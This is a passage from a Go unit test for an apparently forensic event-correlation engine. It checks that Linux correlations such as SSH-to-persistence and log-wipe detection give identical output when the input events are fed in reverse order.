			t.Errorf("Run(): expected non-empty StableID for %s", wantType)
		}
	}

	// Reverse input order and assert identical Linux correlation output (determinism).
	rev := make([]model.Event, len(events))
	for i := range events {
		rev[i] = events[len(events)-1-i]
	}
	out2 := Run("case-e2e", rev)

	for _, typ := range []string{corrLinuxSSHToPersistence, corrLinuxWebDBToRoot, corrLinuxTimestompOrLogWipe} {
		g1 := findCorrsByType(out1, typ)
		g2 := findCorrsByType(out2, typ)
		if !reflect.DeepEqual(g1, g2) {
			t.Errorf("non-deterministic %s output:\nrun1=%+v\nrun2=%+v", typ, g1, g2)
		}
	}
}
